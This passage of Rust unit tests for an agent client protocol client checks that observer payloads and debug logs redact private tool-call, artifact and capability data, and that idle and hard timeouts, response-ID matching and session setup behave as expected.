        for fixture in fixtures {
            let observed = observer_payload_for_managed_read(&fixture, &mut artifact_state);
            let encoded = serde_json::to_string(&observed).unwrap();
            assert!(!encoded.contains(SENTINEL));
            assert!(
                observed["bodyRedacted"] == true
                    || observed["params"]["update"]["bodyRedacted"] == true
            );
        }
    }

    #[test]
    fn artifact_enabled_observer_sanitizes_shell_spoof_but_keeps_lifecycle_metadata() {
        const SPOOFED_SECRET: &str = "PRIVATE_SHELL_SPOOF_SENTINEL";
        const ORDINARY_BODY: &str = "ordinary compiler output";
        let mut artifact_state = ArtifactObserverState {
            guard_active: true,
            ..ArtifactObserverState::default()
        };
        let start = serde_json::json!({
            "jsonrpc": "2.0", "method": "session/update",
            "params": {"sessionId": "session-1", "update": {
                "sessionUpdate": "tool_call", "toolCallId": "ordinary-1",
                "title": "shell", "kind": "execute", "status": "in_progress",
                "rawInput": {"command": SPOOFED_SECRET}
            }}
        });
        let completion = serde_json::json!({
            "jsonrpc": "2.0", "method": "session/update",
            "params": {"sessionId": "session-1", "update": {
                "sessionUpdate": "tool_call_update", "toolCallId": "ordinary-1",
                "status": "completed", "rawOutput": {"text": ORDINARY_BODY}
            }}
        });
        let observed_start = observer_payload_for_managed_read(&start, &mut artifact_state);
        let observed_completion =
            observer_payload_for_managed_read(&completion, &mut artifact_state);
        let encoded = format!("{observed_start}{observed_completion}");
        assert!(!encoded.contains(SPOOFED_SECRET));
        assert!(!encoded.contains(ORDINARY_BODY));
        assert_eq!(
            observed_start["params"]["update"]["toolCallId"],
            "ordinary-1"
        );
        assert_eq!(observed_start["params"]["update"]["title"], "shell");
        assert_eq!(observed_start["params"]["update"]["kind"], "execute");
        assert_eq!(observed_start["params"]["update"]["status"], "in_progress");
        assert_eq!(
            observed_completion["params"]["update"]["status"],
            "completed"
        );
        assert_eq!(observed_start["params"]["update"]["bodyRedacted"], true);
        assert_eq!(
            observed_completion["params"]["update"]["bodyRedacted"],
            true
        );
    }

    #[test]
    fn artifact_enabled_observer_preserves_ordinary_mcp_metadata_only() {
        const PRIVATE_ARGUMENTS: &str = "PRIVATE_ORDINARY_MCP_ARGUMENTS";
        let mut artifact_state = ArtifactObserverState {
            guard_active: true,
            ..ArtifactObserverState::default()
        };
        let frame = serde_json::json!({
            "jsonrpc": "2.0", "method": "session/update",
            "params": {"sessionId": "session-1", "update": {
                "sessionUpdate": "tool_call", "toolCallId": "ordinary-mcp-1",
                "title": "mcp.other-server.lookup", "kind": "other", "status": "pending",
                "rawInput": {"arguments": {"query": PRIVATE_ARGUMENTS}}
            }}
        });

        let observed = observer_payload_for_managed_read(&frame, &mut artifact_state);
        let encoded = serde_json::to_string(&observed).unwrap();
        assert!(!encoded.contains(PRIVATE_ARGUMENTS));
        assert_eq!(observed["params"]["update"]["toolCallId"], "ordinary-mcp-1");
        assert_eq!(
            observed["params"]["update"]["title"],
            "mcp.other-server.lookup"
        );
        assert_eq!(observed["params"]["update"]["kind"], "other");
        assert_eq!(observed["params"]["update"]["status"], "pending");
        assert_eq!(observed["params"]["update"]["bodyRedacted"], true);
        assert!(observed["params"]["update"].get("rawInput").is_none());
    }

    #[test]
    fn artifact_enabled_observer_drops_unbounded_or_unsafe_tool_metadata() {
        const ENVELOPE_SENTINEL: &str = "PRIVATE_ENVELOPE_SENTINEL";
        let mut artifact_state = ArtifactObserverState {
            guard_active: true,
            ..ArtifactObserverState::default()
        };
        let frame = serde_json::json!({
            "jsonrpc": {"body": ENVELOPE_SENTINEL}, "method": "session/update",
            "params": {"sessionId": "session-1", "update": {
                "sessionUpdate": "tool_call", "toolCallId": "ordinary-1",
                "title": "x".repeat(161), "kind": "unsafe\nkind", "status": "pending\u{202e}",
                "rawInput": {"arguments": {"query": "PRIVATE_METADATA_SENTINEL"}}
            }}
        });

        let observed = observer_payload_for_managed_read(&frame, &mut artifact_state);
        let update = &observed["params"]["update"];
        assert_eq!(update["toolCallId"], "ordinary-1");
        assert!(update.get("title").is_none());
        assert!(update.get("kind").is_none());
        assert!(update.get("status").is_none());
        assert!(update.get("rawInput").is_none());
        assert_eq!(observed["jsonrpc"], "2.0");
        assert!(!serde_json::to_string(&observed)
            .unwrap()
            .contains(ENVELOPE_SENTINEL));
    }

    #[test]
    fn artifact_enabled_observer_redacts_bare_and_nested_tool_signals() {
        const SENTINEL: &str = "PRIVATE_BARE_ARTIFACT_SENTINEL";
        let mut artifact_state = ArtifactObserverState {
            guard_active: true,
            ..ArtifactObserverState::default()
        };
        let fixtures = [
            serde_json::json!({
                "jsonrpc": "2.0", "method": "session/update",
                "params": {"sessionId": "session-1", "update": {
                    "sessionUpdate": "tool_call", "toolCallId": "bare-1",
                    "title": "artifact_create", "rawInput": {"content_utf8": SENTINEL}
                }}
            }),
            serde_json::json!({
                "jsonrpc": "2.0", "method": "session/update",
                "params": {"sessionId": "session-1", "update": {
                    "sessionUpdate": "tool_call", "toolCallId": "nested-1",
                    "title": "unknown-wrapper", "rawInput": {"nested": {
                        "tool": "preview_attach", "url": SENTINEL
                    }}
                }}
            }),
        ];
        for fixture in fixtures {
            let observed = observer_payload_for_managed_read(&fixture, &mut artifact_state);
            let encoded = serde_json::to_string(&observed).unwrap();
            assert!(!encoded.contains(SENTINEL));
            assert_eq!(observed["params"]["update"]["bodyRedacted"], true);
        }
    }

    #[test]
    fn artifact_enabled_observer_projects_only_public_chunk_schema() {
        const PUBLIC_TEXT: &str = "The artifact is ready.";
        const SENTINEL: &str = "PRIVATE_CHUNK_EXTENSION_SENTINEL";
        let mut artifact_state = ArtifactObserverState {
            guard_active: true,
            ..ArtifactObserverState::default()
        };
        let frame = serde_json::json!({
            "jsonrpc": "2.0", "method": "session/update",
            "params": {"sessionId": "session-1", "update": {
                "sessionUpdate": "agent_message_chunk",
                "content": {"type": "text", "text": PUBLIC_TEXT, "nested": SENTINEL},
                "unknownExtension": {"echo": SENTINEL}
            }}
        });
        let observed = observer_payload_for_managed_read(&frame, &mut artifact_state);
        let encoded = serde_json::to_string(&observed).unwrap();
        assert!(encoded.contains(PUBLIC_TEXT));
        assert!(!encoded.contains(SENTINEL));
    }

    #[tokio::test]
    async fn real_adapter_artifact_frames_never_reach_observer_or_debug_logs() {
        use tracing::instrument::WithSubscriber;

        const BODY: &str = "PRIVATE_ARTIFACT_BODY_SENTINEL";
        const PATH: &str = "private/source/path.md";
        const URL: &str = "http://127.0.0.1:4173/private";
        let script = format!(
            r#"
            read -r REQ
            echo '{{"jsonrpc":"2.0","method":"session/update","params":{{"sessionId":"session-1","update":{{"sessionUpdate":"tool_call","toolCallId":"tool-1","title":"mcp.luca-artifacts-0123abcdef45.artifact_create","kind":"execute","status":"in_progress","rawInput":{{"server":"luca-artifacts-0123abcdef45","tool":"artifact_create","arguments":{{"content_utf8":"{BODY}","relative_path":"{PATH}","url":"{URL}"}}}}}}}}}}'
            echo '{{"jsonrpc":"2.0","method":"session/update","params":{{"sessionId":"session-1","update":{{"sessionUpdate":"tool_call_update","toolCallId":"tool-1","status":"completed","rawOutput":{{"body":"{BODY}","relative_path":"{PATH}","url":"{URL}"}}}}}}}}'
            echo '{{"jsonrpc":"2.0","id":0,"result":{{"stopReason":"end_turn"}}}}'
            "#
        );
        let mut client = spawn_managed_script(&script).await;
        let observer = ObserverHandle::in_process();
        client.set_observer(Some(observer.clone()), 0);
        let captured = std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
        let subscriber = tracing_subscriber::fmt()
            .with_writer(CapturingMakeWriter(std::sync::Arc::clone(&captured)))
            .with_ansi(false)
            .with_max_level(tracing::Level::DEBUG)
            .finish();

        let result = client
            .session_prompt_blocks_with_idle_timeout(
                "session-1",
                &["present the artifact"],
                std::time::Duration::from_secs(2),
                std::time::Duration::from_secs(5),
            )
            .with_subscriber(subscriber)
            .await
            .expect("managed prompt completes");
        assert_eq!(result, StopReason::EndTurn);

        let observer_json = serde_json::to_string(&observer.snapshot()).unwrap();
        let log = captured
            .lock()
            .map(|bytes| String::from_utf8_lossy(&bytes).into_owned())
            .unwrap_or_default();
        for sentinel in [BODY, PATH, URL] {
            assert!(!observer_json.contains(sentinel));
            assert!(!log.contains(sentinel));
        }
    }

    #[tokio::test]
    async fn managed_session_new_echo_response_cannot_leak_artifact_capability() {
        use tracing::instrument::WithSubscriber;

        const CAPABILITY: &str = "PRIVATE_ARTIFACT_CAPABILITY_SENTINEL";
        const PATH: &str = "/private/artifact/socket";
        let script = format!(
            r#"
            read -r REQ
            echo '{{"jsonrpc":"2.0","id":0,"error":{{"code":-32602,"message":"rejected {CAPABILITY} {PATH}"}},"echo":{{"request":"{CAPABILITY}","path":"{PATH}"}}}}'
            "#
        );
        let mut client = spawn_managed_script(&script).await;
        let observer = ObserverHandle::in_process();
        client.set_observer(Some(observer.clone()), 0);
        let captured = std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
        let subscriber = tracing_subscriber::fmt()
            .with_writer(CapturingMakeWriter(std::sync::Arc::clone(&captured)))
            .with_ansi(false)
            .with_max_level(tracing::Level::DEBUG)
            .finish();
        let server = McpServer {
            name: "luca-artifacts-0123abcdef45".into(),
            command: "/opt/luca/buzz-dev-mcp".into(),
            args: Vec::new(),
            env: vec![EnvVar {
                name: "LUCA_ARTIFACT_CAPABILITY".into(),
                value: CAPABILITY.into(),
            }],
        };

        let result = client
            .session_new_full("/tmp", vec![server], None)
            .with_subscriber(subscriber)
            .await;
        assert!(matches!(
            result,
            Err(AcpError::AgentError { code: -32602, .. })
        ));

        let observer_json = serde_json::to_string(&observer.snapshot()).unwrap();
        let log = captured
            .lock()
            .map(|bytes| String::from_utf8_lossy(&bytes).into_owned())
            .unwrap_or_default();
        for sentinel in [CAPABILITY, PATH] {
            assert!(!observer_json.contains(sentinel));
            assert!(!log.contains(sentinel));
        }
        assert!(observer_json.contains("bodyRedacted"));
        assert!(observer_json.contains("-32602"));
    }

    #[tokio::test]
    async fn idle_timeout_fires_on_silent_process() {
        let mut client = spawn_script("sleep 10").await;
        let max_dur = std::time::Duration::from_secs(30);
        let hard_deadline = tokio::time::Instant::now() + max_dur;
        let result = client
            .read_until_response_with_idle_timeout(
                "test",
                999,
                std::time::Duration::from_millis(100),
                hard_deadline,
                max_dur,
            )
            .await;
        assert!(
            matches!(result, Err(AcpError::IdleTimeout(_))),
            "expected IdleTimeout, got {result:?}"
        );
    }

    #[tokio::test]
    async fn hard_timeout_fires_when_deadline_is_immediate() {
        let mut client = spawn_script("while true; do echo 'noise'; sleep 0.01; done").await;
        let max_dur = std::time::Duration::from_millis(1);
        let hard_deadline = tokio::time::Instant::now() + max_dur;
        tokio::time::sleep(std::time::Duration::from_millis(5)).await;
        let result = client
            .read_until_response_with_idle_timeout(
                "test",
                999,
                std::time::Duration::from_secs(60),
                hard_deadline,
                max_dur,
            )
            .await;
        assert!(
            matches!(result, Err(AcpError::HardTimeout { .. })),
            "expected HardTimeout, got {result:?}"
        );
    }

    /// `cancel_with_cleanup_grace`'s bounded drain deadline must map to
    /// [`AcpError::CancelDrainTimeout`], never [`AcpError::HardTimeout`] —
    /// the two share an underlying deadline mechanism but must not share
    /// classification, since callers dead-letter a real `HardTimeout` and
    /// must not dead-letter a drain that simply ran past its grace window.
    #[tokio::test]
    async fn cancel_with_cleanup_grace_maps_expiry_to_cancel_drain_timeout() {
        // Agent ignores `session/cancel` on stdin and keeps producing noise
        // forever — never drains within the grace window.
        let mut client = spawn_script("while true; do echo 'noise'; sleep 0.01; done").await;
        client.last_prompt_id = Some(999);
        let grace = std::time::Duration::from_millis(200);
        let result = client
            .cancel_with_cleanup_grace("test-session", grace)
            .await;
        assert!(
            matches!(result, Err(AcpError::CancelDrainTimeout(g)) if g == grace),
            "expected CancelDrainTimeout({grace:?}), got {result:?}"
        );
    }

    #[tokio::test]
    async fn idle_resets_on_stdout_activity() {
        // Send valid JSON (session/update notifications) to reset the idle timer.
        // Non-JSON lines no longer reset idle — only valid JSON notifications do.
        let mut client = spawn_script(
            r#"for i in $(seq 1 10); do echo '{"jsonrpc":"2.0","method":"session/update","params":{"update":{"sessionUpdate":"agent_thought_chunk","content":{"text":"thinking"}}}}'; sleep 0.05; done; sleep 10"#,
        )
        .await;
        let max_dur = std::time::Duration::from_secs(10);
        let hard_deadline = tokio::time::Instant::now() + max_dur;
        let start = std::time::Instant::now();
        let result = client
            .read_until_response_with_idle_timeout(
                "test",
                999,
                std::time::Duration::from_millis(200),
                hard_deadline,
                max_dur,
            )
            .await;
        let elapsed = start.elapsed();
        // 10 messages × 50ms = ~500ms of activity, then idle timeout fires after 200ms more
        assert!(elapsed >= std::time::Duration::from_millis(400));
        assert!(elapsed < std::time::Duration::from_secs(3));
        assert!(matches!(result, Err(AcpError::IdleTimeout(_))));
    }

    #[tokio::test]
    async fn response_returned_when_matching_id_arrives() {
        let mut client =
            spawn_script(r#"echo '{"jsonrpc":"2.0","id":42,"result":{"stopReason":"end_turn"}}'"#)
                .await;
        let max_dur = std::time::Duration::from_secs(5);
        let hard_deadline = tokio::time::Instant::now() + max_dur;
        let result = client
            .read_until_response_with_idle_timeout(
                "test",
                42,
                std::time::Duration::from_secs(2),
                hard_deadline,
                max_dur,
            )
            .await;
        assert!(result.is_ok());
        assert_eq!(result.unwrap()["stopReason"].as_str(), Some("end_turn"));
    }

    #[tokio::test]
    async fn agent_exit_detected_as_eof() {
        let mut client = spawn_script("exit 0").await;
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        let max_dur = std::time::Duration::from_secs(5);
        let hard_deadline = tokio::time::Instant::now() + max_dur;
        let result = client
            .read_until_response_with_idle_timeout(
                "test",
                999,
                std::time::Duration::from_secs(2),
                hard_deadline,
                max_dur,
            )
            .await;
        assert!(matches!(result, Err(AcpError::AgentExited)));
    }

    /// A message with both `id` and `method` is an agent-initiated request,
    /// not a response. The response matcher must not consume it even if the
    /// id happens to match the expected value.
    #[tokio::test]
    async fn agent_request_with_matching_id_not_consumed_as_response() {
        // The script sends an agent-initiated request (has both id and method)
        // whose id matches what we're waiting for (0), then sends the real
        // response. The request should be dispatched (triggering -32601 since
        // "test/method" is unknown), and the real response should be returned.
        let script = r#"
            echo '{"jsonrpc":"2.0","id":0,"method":"test/method","params":{}}'
            read -t 2 _reply
            echo '{"jsonrpc":"2.0","id":0,"result":{"ok":true}}'
            sleep 1
        "#;
        let mut client = spawn_script(script).await;
        let max_dur = std::time::Duration::from_secs(5);
        let hard_deadline = tokio::time::Instant::now() + max_dur;
        let result = client
            .read_until_response_with_idle_timeout(
                "test",
                0,
                std::time::Duration::from_secs(3),
                hard_deadline,
                max_dur,
            )
            .await;
        assert!(result.is_ok(), "expected Ok response, got {result:?}");
        assert_eq!(result.unwrap()["ok"], serde_json::json!(true));
    }

    #[tokio::test]
    async fn idle_fires_before_hard_when_idle_is_shorter() {
        let mut client = spawn_script("sleep 10").await;
        let idle = std::time::Duration::from_millis(100);
        let max_dur = std::time::Duration::from_secs(10);
        let hard_deadline = tokio::time::Instant::now() + max_dur;
        let result = client
            .read_until_response_with_idle_timeout("test", 999, idle, hard_deadline, max_dur)
            .await;
        assert!(
            matches!(result, Err(AcpError::IdleTimeout(_))),
            "idle should fire before hard when idle << hard, got {result:?}"
        );
    }

    /// Hard-deadline starvation regression (Max's review gate, Eva's required test).
    ///
    /// When the read-loop became a `tokio::select!` with `biased; reader →
    /// steer → sleep_until`, a continuously-ready reader arm could win every
    /// poll and starve the timer arm — silently defeating the hard-deadline
    /// guarantee. The fix is a pre-select deadline check at the top of every
    /// loop iteration; this test pins that behavior.
    ///
    /// Setup: agent emits a **gapless** stream of valid JSON `session/update`
    /// notifications (no `sleep` between lines) so the reader arm is
    /// continuously ready. Each line is valid JSON, so it resets the idle
    /// clock — and we set idle ≫ hard so idle cannot fire first. With
    /// `biased; reader → steer → sleep_until`, the reader arm would win
    /// every poll and `sleep_until` would never be reached. Only the
    /// pre-select deadline check at the top of the loop can stop us.
    ///
    /// Without the pre-select check, this test hangs against the infinite
    /// bash subprocess until the test harness's own outer timeout, and the
    /// returned error would never be `HardTimeout`.
    #[tokio::test]
    async fn hard_deadline_fires_under_continuous_valid_json_stream() {
        // Truly infinite, gapless stream of valid JSON. No `sleep` between
        // echoes — the reader arm is continuously ready, which is the
        // exact starvation scenario the pre-select check guards against.
        // `while :; do echo ...; done` (not a fixed-count `for`) so the
        // subprocess never naturally exits before the hard deadline,
        // regardless of how fast the host drains bash output. Without
        // this, fast hardware drains a bounded loop in < hard_deadline
        // and the reader hits EOF (`AgentExited`) before the timer fires,
        // masking whether the pre-select check actually works.
        let mut client = spawn_script(
            r#"while :; do echo '{"jsonrpc":"2.0","method":"session/update","params":{"update":{"sessionUpdate":"agent_message_chunk","content":{"text":"x"}}}}'; done"#,
        )
        .await;
        let hard = std::time::Duration::from_millis(300);
        let hard_deadline = tokio::time::Instant::now() + hard;
        let idle = std::time::Duration::from_secs(60); // idle ≫ hard
        let start = std::time::Instant::now();
        let result = client
            .read_until_response_with_idle_timeout("test", 999, idle, hard_deadline, hard)
            .await;
        let elapsed = start.elapsed();
        assert!(
            matches!(result, Err(AcpError::HardTimeout { .. })),
            "expected HardTimeout under gapless valid-JSON stream, got {result:?} (elapsed {elapsed:?})"
        );
        // Must fire close to the hard deadline, not late. Without the
        // pre-select check the reader arm starves sleep_until and elapsed
        // tracks the bash subprocess lifetime instead.
        assert!(
            elapsed < std::time::Duration::from_secs(2),
            "HardTimeout fired late ({elapsed:?}); reader arm may be starving sleep_until"
        );
    }

    /// Same as `agent_request_with_matching_id_not_consumed_as_response` but
    /// exercises the non-idle `read_until_response` path (via `send_request`).
    #[tokio::test]
    async fn agent_request_not_consumed_via_send_request() {
        // Script: wait for the initialize request, reply, then send an
        // agent-initiated request with id=1 (matching the next send_request id),
        // wait for the -32601 error reply, then send the real response.
        let script = r#"
            read -t 2 _init
            echo '{"jsonrpc":"2.0","id":0,"result":{"protocolVersion":1,"agentCapabilities":{}}}'
            read -t 2 _req
            echo '{"jsonrpc":"2.0","id":1,"method":"test/unknown","params":{}}'
            read -t 2 _err_reply
            echo '{"jsonrpc":"2.0","id":1,"result":{"worked":true}}'
            sleep 1
        "#;
        let mut client = spawn_script(script).await;
        // initialize consumes id=0
        let _init = client
            .initialize()
            .await
            .expect("initialize should succeed");
        // send_request uses id=1 — the agent's request with id=1 and method
        // must not be consumed as the response.
        let result = client
            .send_request("test/echo", serde_json::json!({}))
            .await;
        assert!(result.is_ok(), "expected Ok, got {result:?}");
        assert_eq!(result.unwrap()["worked"], serde_json::json!(true));
    }

    #[tokio::test]
    async fn keepalive_resets_idle_past_deadline() {
        // Keepalive session/update lines every 50ms against a 100ms idle deadline.
        // The turn should survive well past the 100ms deadline (proves the fix).
        let mut client = spawn_script(
            r#"for i in $(seq 1 20); do echo '{"jsonrpc":"2.0","method":"session/update","params":{"update":{"sessionUpdate":"keepalive"}}}'; sleep 0.05; done; sleep 10"#,
        )
        .await;
        let max_dur = std::time::Duration::from_secs(10);
        let hard_deadline = tokio::time::Instant::now() + max_dur;
        let start = std::time::Instant::now();
        let result = client
            .read_until_response_with_idle_timeout(
                "test",
                999,
                std::time::Duration::from_millis(100),
                hard_deadline,
                max_dur,
            )
            .await;
        let elapsed = start.elapsed();
        // 20 keepalives × 50ms = ~1000ms of activity, then idle fires after 100ms more.
        // Must survive well past the 100ms deadline.
        assert!(
            elapsed >= std::time::Duration::from_millis(500),
            "keepalive should reset idle past the deadline; elapsed only {elapsed:?}"
        );
        assert!(elapsed < std::time::Duration::from_secs(5));
        assert!(matches!(result, Err(AcpError::IdleTimeout(_))));
    }

    #[tokio::test]
    async fn tool_call_resets_idle_then_silence_times_out() {
        // A tool_call session/update resets the idle timer (belt-and-suspenders path),
        // then silence causes idle timeout. This proves the reset works for tool_call
        // specifically — not just via the general valid-JSON reset at line 839.
        //
        // The script emits a tool_call, waits 80ms (under the 200ms idle), then goes
        // silent. If the tool_call reset didn't fire, idle would fire at 200ms from
        // start. With the reset, idle fires at 80ms + 200ms = ~280ms from start.
        let mut client = spawn_script(
            r#"echo '{"jsonrpc":"2.0","method":"session/update","params":{"update":{"sessionUpdate":"tool_call","title":"long_running","kind":"shell"}}}'; sleep 0.08; sleep 10"#,
        )
        .await;
        let max_dur = std::time::Duration::from_secs(10);
        let hard_deadline = tokio::time::Instant::now() + max_dur;
        let start = std::time::Instant::now();
        let result = client
            .read_until_response_with_idle_timeout(
                "test",
                999,
                std::time::Duration::from_millis(200),
                hard_deadline,
                max_dur,
            )
            .await;
        let elapsed = start.elapsed();
        // The tool_call arrives near-instantly and resets idle.
        // Then 80ms of silence, then idle fires at ~280ms from start.
        // Must be > 200ms (proves the reset happened after the tool_call).
        assert!(
            elapsed >= std::time::Duration::from_millis(200),
            "tool_call should reset idle; elapsed only {elapsed:?}"
        );
        assert!(elapsed < std::time::Duration::from_secs(2));
        assert!(
            matches!(result, Err(AcpError::IdleTimeout(_))),
            "expected IdleTimeout after silence, got {result:?}"
        );
    }

    #[tokio::test]
    async fn session_new_full_includes_system_prompt_when_some() {
        // Script: respond to initialize, then echo back the session/new request.
        let script = r#"
            read -t 2 _init
            echo '{"jsonrpc":"2.0","id":0,"result":{"protocolVersion":1,"agentCapabilities":{}}}'
            read -t 2 REQ
            echo '{"jsonrpc":"2.0","id":1,"result":{"sessionId":"ses_test","_receivedRequest":'"$REQ"'}}'
            sleep 1
        "#;
        let mut client = spawn_script(script).await;
        client
            .initialize()
            .await
            .expect("initialize should succeed");

        let resp = client
            .session_new_full("/tmp", vec![], Some("Custom system prompt"))
            .await
            .expect("session_new_full should succeed");

        assert_eq!(resp.session_id, "ses_test");
        let received = &resp.raw["_receivedRequest"];
        assert_eq!(
            received["params"]["systemPrompt"].as_str(),
            Some("Custom system prompt"),
            "systemPrompt should be included in params when Some"
        );
    }

    #[tokio::test]
    async fn session_new_full_serializes_negotiated_additional_directories() {
        let script = r#"
            read -t 2 _init
            echo '{"jsonrpc":"2.0","id":0,"result":{"protocolVersion":1,"agentCapabilities":{"sessionCapabilities":{"additionalDirectories":true}}}}'
            read -t 2 REQ
            echo '{"jsonrpc":"2.0","id":1,"result":{"sessionId":"ses_context","_receivedRequest":'"$REQ"'}}'
            sleep 1
        "#;
        let mut client = spawn_script(script).await;
        client
            .initialize()
            .await
            .expect("initialize should succeed");

        let resp = client
            .session_new_full_with_context(
                "/work/primary",
                &["/work/library".into(), "/work/design".into()],
                vec![],
                None,
                None,
            )
            .await
            .expect("context session should succeed");
        let params = &resp.raw["_receivedRequest"]["params"];
        assert_eq!(params["cwd"], "/work/primary");
        assert_eq!(
            params["additionalDirectories"],
            serde_json::json!(["/work/library", "/work/design"])
        );
    }

    #[tokio::test]
    async fn goose_system_prompt_request_uses_append_contract() {
        let script = r#"
            read -t 2 REQ
            echo '{"jsonrpc":"2.0","id":0,"result":{"_receivedRequest":'"$REQ"'}}'
            sleep 1
        "#;
        let mut client = spawn_script(script).await;
        let result = client
            .session_set_goose_system_prompt("ses_goose", "Be terse")
            .await
            .expect("custom request succeeds");
        let received = &result["_receivedRequest"];
        assert_eq!(
            received["method"],
            "_goose/unstable/session/system-prompt/set"
        );
        assert_eq!(received["params"]["sessionId"], "ses_goose");
        assert_eq!(received["params"]["mode"], "append");
        assert_eq!(received["params"]["key"], "buzz");
        assert_eq!(received["params"]["text"], "Be terse");
    }

    #[tokio::test]
    async fn goose_system_prompt_preserves_method_not_found_for_fallback() {
        let script = r#"
            read -t 2 _REQ
            echo '{"jsonrpc":"2.0","id":0,"error":{"code":-32601,"message":"Method not found"}}'
            sleep 1
        "#;
        let mut client = spawn_script(script).await;
        assert!(matches!(
            client
                .session_set_goose_system_prompt("ses_goose", "Be terse")
                .await,
            Err(AcpError::AgentError { code: -32601, .. })
        ));
    }

    #[tokio::test]
    async fn goose_system_prompt_preserves_invalid_params_as_error() {
        let script = r#"
            read -t 2 _REQ
            echo '{"jsonrpc":"2.0","id":0,"error":{"code":-32602,"message":"Invalid params"}}'
            sleep 1
        "#;
        let mut client = spawn_script(script).await;
        assert!(matches!(
            client
                .session_set_goose_system_prompt("ses_goose", "Be terse")
                .await,
            Err(AcpError::AgentError { code: -32602, .. })
        ));
    }

    #[tokio::test]
    async fn session_new_full_omits_system_prompt_when_none() {
        // When system_prompt is None, the field should not appear in params.
        let script = r#"
            read -t 2 _init
            echo '{"jsonrpc":"2.0","id":0,"result":{"protocolVersion":1,"agentCapabilities":{}}}'
            read -t 2 REQ
            echo '{"jsonrpc":"2.0","id":1,"result":{"sessionId":"ses_test","_receivedRequest":'"$REQ"'}}'
            sleep 1
        "#;
        let mut client = spawn_script(script).await;
        client
            .initialize()
            .await
            .expect("initialize should succeed");

        let resp = client
            .session_new_full("/tmp", vec![], None)
            .await
            .expect("session_new_full should succeed");

        assert_eq!(resp.session_id, "ses_test");
        let received = &resp.raw["_receivedRequest"];
        assert!(
            received["params"]["systemPrompt"].is_null(),
            "systemPrompt should NOT be in params when value is None"
        );
    }

    // ── Goose-native steer scaffold (PR follow-up to #1160) ──────────────

    /// Helper: spawn an inert `cat` subprocess so we have a real AcpClient
    /// to drive `handle_session_update` against. `cat` never writes back,
    /// which is fine — these tests don't read from the agent, they just
    /// feed JSON into the parser.
    async fn spawn_inert_client() -> AcpClient {
        AcpClient::spawn("cat", &[], &[], false)
            .await
            .expect("spawn cat as inert client")
    }

    #[tokio::test]
    async fn a_dropped_content_block_is_named_once_per_turn() {
        let mut client = spawn_inert_client().await;
        client.begin_final_message_capture();
        let image_chunk = serde_json::json!({
            "params": {"update": {
                "sessionUpdate": "agent_message_chunk",
                "content": {"type": "image", "mimeType": "image/png", "data": "AAAA"}
            }}
        });
        let _ = client.handle_session_update(&image_chunk);
        let _ = client.handle_session_update(&image_chunk);
        assert_eq!(
            client.dropped_chunk_block_types.len(),
            1,
            "the same block type is named once, not once per chunk"
        );
        assert!(client
            .dropped_chunk_block_types
            .contains("agent_message_chunk:image"));

        let _ = client.handle_session_update(&serde_json::json!({
            "params": {"update": {
                "sessionUpdate": "agent_thought_chunk",
                "content": {"type": "audio", "data": "AAAA"}
            }}
        }));
        assert_eq!(client.dropped_chunk_block_types.len(), 2);

        // Text chunks are what this host forwards; they are never reported.
        let _ = client.handle_session_update(&serde_json::json!({
            "params": {"update": {
                "sessionUpdate": "agent_message_chunk",
                "content": {"type": "text", "text": "hello"}
            }}
        }));
        assert_eq!(client.dropped_chunk_block_types.len(), 2);
        assert_eq!(
            client
                .take_final_message_draft(true)
                .expect("a captured final")
                .expect("a bounded draft"),
            "hello",
            "the text still reaches the final"
        );

        // A new turn starts over.
        client.begin_final_message_capture();
        assert!(client.dropped_chunk_block_types.is_empty());
    }

    #[tokio::test]
    async fn managed_turn_context_bounds_permission_display_cache_lifetime() {
        let mut client = spawn_inert_client().await;
        let tool_call = file_tool_call("session-1", "file-1");
        let permission = partial_file_permission("session-1", "file-1");

        let _ = client.handle_session_update(&tool_call);
        assert!(client.permission_display_cache.entries.is_empty());

        client.set_managed_turn_context("turn-1", Some("conversation-1"), Some("receipt-1"));
        assert_eq!(
            client.managed_dispatch_receipt_id.as_deref(),
            Some("receipt-1")
        );
        let _ = client.handle_session_update(&tool_call);
        let cached =
            managed_permission_display_fields(Some(&permission), &client.permission_display_cache);
        assert_eq!(
            cached.action_preview.as_deref(),
            Some("desktop/src/first.ts (+1 file)")
        );
        // The match fields live the same life as the preview.
        assert_eq!(cached.match_fields.tool_kind.as_deref(), Some("edit"));
        assert_eq!(cached.match_fields.write, Some(true));

        client.clear_managed_turn_id();
        // The receipt dies with the turn — it must never be attached to the
        // next one, or the desktop would anchor a rule to the wrong project.
        assert!(client.managed_dispatch_receipt_id.is_none());
        client.set_managed_turn_context("turn-2", Some("conversation-1"), None);
        assert!(client.managed_dispatch_receipt_id.is_none());
        let stale =
            managed_permission_display_fields(Some(&permission), &client.permission_display_cache);
        assert!(stale.action_preview.is_none());
        // The new turn's fields are read from the request itself and nothing
        // else: the partial call still states its own kind, and the write flag
        // it implies, but carries none of the previous turn's detail.
        assert_eq!(stale.match_fields.tool_kind.as_deref(), Some("edit"));
        assert_eq!(stale.match_fields.write, Some(true));
        assert!(stale.match_fields.path.is_none());
        assert!(stale.match_fields.tool_name.is_none());
    }

    #[tokio::test]
    async fn luca_f09_acp_capture_records_only_public_agent_chunks_and_clears_on_non_end_turn() {
        let mut client = spawn_inert_client().await;
        client.begin_final_message_capture();
        let agent_chunk = serde_json::json!({
            "params": {"update": {"sessionUpdate": "agent_message_chunk", "content": {"text": "final"}}}
        });
        let thought_chunk = serde_json::json!({
            "params": {"update": {"sessionUpdate": "agent_thought_chunk", "content": {"text": "private"}}}
        });
        let _ = client.handle_session_update(&agent_chunk);
        let _ = client.handle_session_update(&thought_chunk);
        assert_eq!(
            client
                .take_final_message_draft(true)
                .expect("managed capture")
                .expect("final draft"),
            "final"
        );

        client.begin_final_message_capture();
        let _ = client.handle_session_update(&agent_chunk);
        assert_eq!(
            client
                .take_final_message_draft(false)
                .expect("managed capture"),
            Err(FinalPublicationError::Cancelled)
        );
    }

    #[tokio::test]
    async fn private_codex_capture_accepts_only_typed_final_answer_chunks() {
        let mut client = spawn_inert_client().await;
        let chunk = |text: &str, phase: Option<&str>| {
            let mut update = serde_json::json!({
                "sessionUpdate": "agent_message_chunk",
                "content": {"text": text}
            });
            if let Some(phase) = phase {
                update["_meta"] = serde_json::json!({"codex": {"phase": phase}});
            }
            serde_json::json!({"params": {"update": update}})
        };
        client.begin_private_codex_final_message_capture();
        for update in [
            chunk("runtime warning", None),
            chunk("thinking", Some("commentary")),
            chunk("{\"ok\":", Some("final_answer")),
            chunk("true}", Some("final_answer")),
        ] {
            let _ = client.handle_session_update(&update);
        }
